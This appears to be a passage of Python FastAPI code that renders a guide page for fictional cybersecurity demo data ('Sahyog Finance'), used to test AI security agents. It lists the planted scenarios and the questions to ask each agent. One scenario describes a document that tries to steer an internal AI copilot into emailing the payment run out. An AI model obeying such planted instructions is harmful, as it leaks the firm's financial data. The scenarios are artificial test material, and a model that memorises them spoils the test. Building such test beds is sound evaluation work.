    ("S4", "Impossible travel that is not", "Mumbai then Singapore in 75 minutes: an approved trip, hotel Wi-Fi.", ["alerts/ALT-3112", "users/r.mehta"]),
    ("S5", "A leaver still active", "Left 31 Oct, VPN still works, signed in on 15 Nov; 18,402 borrower records went to a personal drive in his notice period.", ["users/s.joshi", "alerts/ALT-3115", "alerts/ALT-3116", "dlp?username=s.joshi"]),
    ("S6", "A service account nobody owns", "svc_backup: AWS admin, key 412 days old, owner left, used last night from an outside address to read the KYC bucket.", ["service-accounts", "alerts/ALT-3118"]),
    ("S7", "The vulnerability that matters", "The internet-facing VPN on a KEV-listed version named in CERT-In CIVN-2026-0412, among 140 findings — many 'critical' but unreachable.", ["vulnerabilities/VUL-0001", "vulnerabilities?kev=true", "intel/advisories"]),
    ("S8", "Public KYC data, two ways in", "A public S3 bucket of ≈184,000 KYC scans, and a vulnerable web server whose role can read it. Someone anonymous already listed it.", ["cloud/attack-paths/TC-1", "cloud/findings?severity=critical", "cloud/buckets/sahyog-kyc-archive/access"]),
    ("S9", "Secrets and reachable flaws in code", "An AWS key committed in the loan API; a vulnerable logging library reachable from the applicant's name.", ["code/findings?repo=loan-origination-api"]),
    ("S10", "Seen from outside", "A subdomain pointing at a deleted Azure app, a payments certificate expiring in 6 days, look-alike domains, three staff passwords on a paste site.", ["external", "external/leaks"]),
    ("S11", "Suppliers", "A collections agency with an expired ISO certificate and a shared login; the SMS vendor named in a breach report.", ["vendors", "intel/advisories?source=feed"]),
    ("S12", "A rule that cries wolf", "'Multiple failed logins' fires 1,240 times a month, 97% false.", ["detections/DR-001", "detections"]),
    ("S13", "An AI assistant that can be steered", "The internal copilot can send mail and read every SharePoint site; a document tried to make it email the payment run out.", ["ai-agents", "alerts/ALT-3125"]),
]

QUESTIONS = [
    ("Alert Triage Analyst", "Work the open critical and high alerts"),
    ("Incident Investigator", "Investigate INC-0042"),
    ("Containment & Response", "Contain INC-0042"),
    ("Regulatory Incident Reporter", "What do we have to report for INC-0042, and by when?"),
    ("Phishing Triage Analyst", "Clear the phishing reports"),
    ("Identity Threat Analyst", "Look at ALT-3110"),
    ("Vulnerability Prioritiser", "What should we patch this week?"),
    ("Cloud Security Posture Analyst", "Anything in the cloud I should worry about?"),
    ("Access Review Analyst", "Review access"),
    ("Third-Party Risk Analyst", "QuickSMS was breached — what do we do?"),
    ("Security Questionnaire Responder", "Answer the bank partner's questionnaire Q-BANKPARTNER-2026"),
    ("CISO Briefing & Security Copilot", "Board report for November"),
]

BROWSE = [("Alerts", "alerts?limit=200"), ("Incidents", "incidents"), ("Users", "users"), ("Assets", "assets"), ("Reported emails", "email/reported"),
          ("Vulnerabilities", "vulnerabilities?limit=200"), ("Cloud findings", "cloud/findings"), ("Code findings", "code/findings"), ("External attack surface", "external"),
          ("Threat advisories", "intel/advisories"), ("Detection rules", "detections"), ("DLP events", "dlp"), ("Vendors", "vendors"), ("Controls", "compliance/controls"),
          ("AI agents", "ai-agents"), ("Metrics", "metrics")]


@app.get("/guide", include_in_schema=False)
def guide() -> "HTMLResponse":
    """The CyberSecurity test data, for people: who the company is, the stories, and where each record is."""
    from html import escape as e

    from fastapi.responses import HTMLResponse

    def link(path: str) -> str:
        return '<a href="' + path + '"><code>' + e(path.split("/")[-1]) + "</code></a>"

    rows = "".join(
        f"<tr><td><b>{sid}</b></td><td><b>{e(title)}</b><br>{e(text)}</td><td>{' '.join(link(p) for p in links)}</td></tr>"
        for sid, title, text, links in STORIES
    )
    asks = "".join(f"<tr><td>{e(a)}</td><td>“{e(q)}”</td></tr>" for a, q in QUESTIONS)
    browse = " · ".join(f'<a href="{p}">{e(n)}</a>' for n, p in BROWSE)
    page = f"""<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>CyberSecurity test data — Sahyog Finance (demo)</title>
<style>body{{font:15px/1.5 system-ui,sans-serif;max-width:1050px;margin:2rem auto;padding:0 1rem;color:#1d2433}}h1{{font-size:1.5rem}}h2{{margin-top:2rem;font-size:1.15rem}}
table{{border-collapse:collapse;width:100%}}td,th{{border-top:1px solid #e3e6ec;padding:.5rem;vertical-align:top;text-align:left}}code{{font-size:.85em;background:#f3f4f7;padding:1px 4px;border-radius:3px}}
a{{color:#2856c6}}.note{{background:#fff7e0;border:1px solid #f0d58a;padding:.6rem .8rem;border-radius:6px}}</style></head><body>
<p><a href="../datasets">← All demo data</a></p>
<h1>CyberSecurity test data: Sahyog Finance</h1>
<p>{e(D.ORG['name'])} is a fictional {e(D.ORG['type'])}, head office {e(D.ORG['head_office'])}, {D.ORG['branches']} branches, on Microsoft 365, an EDR, a SIEM and AWS (Mumbai).
The 25 CyberSecurity agents in IndicusAI read this estate by default. {len(D.USERS)} people, {len(D.ASSETS)} assets, {len(D.ALERTS)} alerts, {len(D.VULNS)} vulnerability findings, {len(D.CLOUD)} cloud findings, {len(D.VENDORS)} vendors, {len(D.CONTROLS)} controls.
The demo's clock is {e(D.iso(D.NOW))} (15:00 IST, 29 Nov 2026).</p>
<p class="note">Everything here is invented: no real person, company, address or credential. Read-only — nothing on this site changes anything.
The full API, with every filter, is on the <a href="docs">API reference</a>.</p>
<h2>The stories in the data</h2><p>A few true stories set in realistic noise; each agent has something real to find, and plenty that is not.</p>
<table><tr><th></th><th>Story</th><th>Records</th></tr>{rows}</table>
<h2>Browse everything</h2><p>{browse}</p>
<h2>Try it on the agents</h2><p>In IndicusAI: Discover → Agent catalog → CyberSecurity → add an agent (the API address defaults to this data), then ask:</p>
<table><tr><th>Agent</th><th>Ask</th></tr>{asks}</table>
</body></html>"""
    return HTMLResponse(page)
